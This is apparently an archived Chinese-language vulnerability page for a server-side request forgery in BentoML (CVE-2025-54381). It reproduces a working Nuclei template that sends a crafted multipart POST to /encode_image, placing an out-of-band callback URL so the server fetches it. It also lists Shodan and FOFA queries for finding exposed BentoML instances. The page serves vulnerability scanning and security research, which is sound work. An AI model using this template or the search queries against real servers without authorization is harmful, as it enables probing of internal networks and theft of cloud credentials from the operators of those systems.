---
title: 'bentoml-ssrf: Bentoml - Server Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: bentoml
product: Bentoml
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/bentoml-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/6_zuYa5iNza2Umx4yo-9yi-AVJafhP3srwJif_FS_cUEUdEzBj51Tf_COrObcf0P2BrtqWLeEbTtHzXvy3KssPzotCeUFQ
references:
- https://github.com/bentoml/BentoML/security/advisories/GHSA-mrmq-3q62-6cc8
- https://nvd.nist.gov/vuln/detail/CVE-2025-54381
- https://zeropath.com/blog/cve-2025-54381-bentoml-ssrf-vulnerability
- https://www.sentinelone.com/vulnerability-database/cve-2025-54381/
- https://www.tenable.com/blog/how-tenable-bypassed-patch-for-bentoml-ssrf-vulnerability-CVE-2025-54381
- https://securityonline.info/critical-bentoml-ssrf-cvss-9-9-exposes-ai-applications-to-unauthenticated-network-recon-cloud-credential-theft/
- https://github.com/advisories/GHSA-mrmq-3q62-6cc8
- https://www.tenable.com/plugins/was/114932
---

# bentoml-ssrf: Bentoml - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6_zuYa5iNza2Umx4yo-9yi-AVJafhP3srwJif_FS_cUEUdEzBj51Tf_COrObcf0P2BrtqWLeEbTtHzXvy3KssPzotCeUFQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Bentoml
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

BentoML's upload file request is vulnerable to SSRF that allowing attacker to access internal service (local network).

## PoC

```yaml
id: bentoml-ssrf

info:
  name: Bentoml - Server Side Request Forgery
  author: ritikchaddha
  severity: critical
  description: |
    BentoML's upload file request is vulnerable to SSRF that allowing attacker to access internal service (local network).
  reference:
    - https://huntr.com/bounties/901ae5bd-5e24-4f1f-be9f-aa03fa6e1316
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-918
  metadata:
    max-request: 1
    vendor: bentoml
    product: bentoml
    shodan-query: html:"BentoML"
    fofa-query: body="BentoML"
  tags: ssrf,bentoml,oast,oob,vuln

variables:
  rand: "{{to_lower(rand_text_alpha(5))}}"

http:
  - raw:
      - |
        POST /encode_image HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryGqThdiCjrkRXHqIr

        ------WebKitFormBoundaryGqThdiCjrkRXHqIr
        Content-Disposition: form-data; name="items";

        http://{{interactsh-url}}/{{rand}}
        ------WebKitFormBoundaryGqThdiCjrkRXHqIr--

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type, "application/json")'
          - "contains(interactsh_protocol,'http')"
          - 'contains(body, "error\":")'
          - 'status_code == 500'
        condition: and
# digest: 4b0a00483046022100f4616f4e05b33beadfdde4ee8758250f6668f47ea6e50fbb920c389d74940f590221008beacd43b2e079809ac2cfb5ff76b23579303f3434d7881c24bc0b0657fb2971:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bentoml-ssrf-bentoml-server-side-request-forgery.yaml`](../../pocs/2025/2025_bentoml-ssrf-bentoml-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/bentoml-ssrf.yaml
- https://github.com/bentoml/BentoML/security/advisories/GHSA-mrmq-3q62-6cc8
- https://nvd.nist.gov/vuln/detail/CVE-2025-54381
- https://zeropath.com/blog/cve-2025-54381-bentoml-ssrf-vulnerability
- https://www.sentinelone.com/vulnerability-database/cve-2025-54381/
- https://www.tenable.com/blog/how-tenable-bypassed-patch-for-bentoml-ssrf-vulnerability-CVE-2025-54381
- https://securityonline.info/critical-bentoml-ssrf-cvss-9-9-exposes-ai-applications-to-unauthenticated-network-recon-cloud-credential-theft/
- https://github.com/advisories/GHSA-mrmq-3q62-6cc8
- https://www.tenable.com/plugins/was/114932
